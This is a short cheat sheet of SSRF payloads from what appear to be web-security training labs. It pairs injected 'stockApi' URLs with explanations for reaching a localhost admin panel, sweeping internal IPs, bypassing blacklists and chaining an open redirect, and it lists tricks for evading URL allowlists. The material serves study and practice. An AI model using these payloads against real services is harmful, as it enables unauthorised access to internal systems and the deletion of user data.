# SSRF

## Payloads

| Lab | Context / sink | Payload | Why it works |
|-----|----------------|---------|--------------|
| Basic SSRF against the local server | `POST /product/stock`, `stockApi=` | `stockApi=http://localhost/admin` then `http://localhost/admin/delete?username=carlos` | Server fetches the URL you give it; `localhost` reaches the admin panel that's blocked externally |
| Basic SSRF against another back-end system | `stockApi=` | `stockApi=http://192.168.0.X:8080/admin` (sweep X) | Back-end can reach an internal host the client can't; brute-force the last octet to find the admin box |
| Blacklist-based filter bypass | `stockApi=` (blocks `localhost`/`127.0.0.1`) | `http://127.1/AdMiN/delete?username=carlos` | Alternative IP format `127.1` + mixed-case `AdMiN` dodge naive string filters |
| Filter bypass via open redirection | `stockApi=` + `path=` on a redirect endpoint | `stockApi=http://weliketoshop.net/product/nextProduct?currentProductId=6&path=http://192.168.0.68/admin` | Allowed host has an open redirect; the fetcher follows it to the internal target |

## Notes

Filter-evasion tricks for a URL allowlist:
- Credentials before host: `https://expected-host:pw@evil-host`
- Fragment: `https://evil-host#expected-host`
- DNS hierarchy: `https://expected-host.evil-host`
- URL-encode / double-encode characters where filter and fetcher decode differently.
- Combine the above.
